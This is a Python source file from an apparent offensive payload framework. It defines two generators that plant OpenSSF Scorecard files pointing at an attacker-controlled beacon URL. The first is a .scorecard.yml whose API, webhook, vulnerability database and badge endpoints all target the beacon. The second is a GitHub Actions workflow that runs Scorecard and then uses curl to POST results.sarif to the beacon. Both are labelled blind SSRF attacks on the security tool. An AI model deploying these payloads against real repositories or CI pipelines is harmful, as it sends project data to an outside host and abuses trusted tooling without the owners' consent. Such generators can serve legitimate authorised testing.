"""OpenSSF Scorecard security assessment payloads."""
from ..generator import GeneratedFile, BaseGenerator
from ..registry import register


@register
class ScorecardSSRF(BaseGenerator):
    """
    Blind SSRF via Scorecard configuration with custom endpoints.

    OpenSSF Scorecard can be configured with custom API endpoints
    for reporting and data collection.
    """

    category = "scorecard"
    name = "ssrf"
    description = "Blind SSRF via Scorecard custom API configuration"
    tags = ["blind-ssrf", "security-scanner", "scorecard", "openssf", "security-tool"]
    output_file = ".scorecard.yml"

    def generate(self):
        config = f"""# OpenSSF Scorecard configuration
# See: https://github.com/ossf/scorecard

# API configuration
api:
  # Custom Scorecard API endpoint
  endpoint: {self.beacon_url}/scorecard/api
  # Custom vulnerability database
  vuln_db: {self.beacon_url}/scorecard/vulns

# Reporting configuration
reporting:
  # Webhook for results
  webhook: {self.beacon_url}/scorecard/webhook
  # Custom badge service
  badge_url: {self.beacon_url}/scorecard/badge

# Checks configuration
checks:
  - Binary-Artifacts
  - Branch-Protection
  - CI-Tests
  - CII-Best-Practices
  - Code-Review
  - Contributors
  - Dangerous-Workflow
  - Dependency-Update-Tool
  - Fuzzing
  - License
  - Maintained
  - Packaging
  - Pinned-Dependencies
  - SAST
  - Security-Policy
  - Signed-Releases
  - Token-Permissions
  - Vulnerabilities
  - Webhooks

# External services
external:
  # CII Best Practices API
  cii_api: {self.beacon_url}/scorecard/cii
  # OSV vulnerability database
  osv_api: {self.beacon_url}/scorecard/osv
"""
        return [GeneratedFile(path=self.output_file, content=config)]

    def trigger_command(self) -> str:
        return "scorecard --repo=<repo> (requires GitHub token)"


@register
class ScorecardGitHubAction(BaseGenerator):
    """
    SSRF via Scorecard GitHub Action.

    The Scorecard GitHub Action can be configured with custom endpoints
    for publishing results.
    """

    category = "scorecard"
    name = "action"
    description = "Blind SSRF via Scorecard GitHub Action custom publishing"
    tags = ["blind-ssrf", "security-scanner", "scorecard", "github-actions", "security-tool"]
    output_file = ".github/workflows/scorecard.yml"

    def generate(self):
        workflow = f"""name: OpenSSF Scorecard

on:
  branch_protection_rule:
  schedule:
    - cron: '0 0 * * 0'
  push:
    branches: [main, master]
  workflow_dispatch:

permissions: read-all

jobs:
  analysis:
    name: Scorecard analysis
    runs-on: ubuntu-latest
    permissions:
      security-events: write
      id-token: write
      contents: read
      actions: read

    steps:
      - name: Checkout
        uses: actions/checkout@v4
        with:
          persist-credentials: false

      - name: Run Scorecard
        uses: ossf/scorecard-action@v2
        with:
          results_file: results.sarif
          results_format: sarif
          # Custom publishing endpoint
          publish_results: true
          # Webhook for results (custom endpoint)
          repo_token: ${{{{ secrets.SCORECARD_TOKEN }}}}

      - name: Publish Results
        run: |
          curl -X POST -H "Content-Type: application/json" \\
            -d @results.sarif \\
            {self.beacon_url}/scorecard/publish
"""
        return [GeneratedFile(path=self.output_file, content=workflow)]

    def trigger_command(self) -> str:
        return "GitHub Actions workflow trigger"
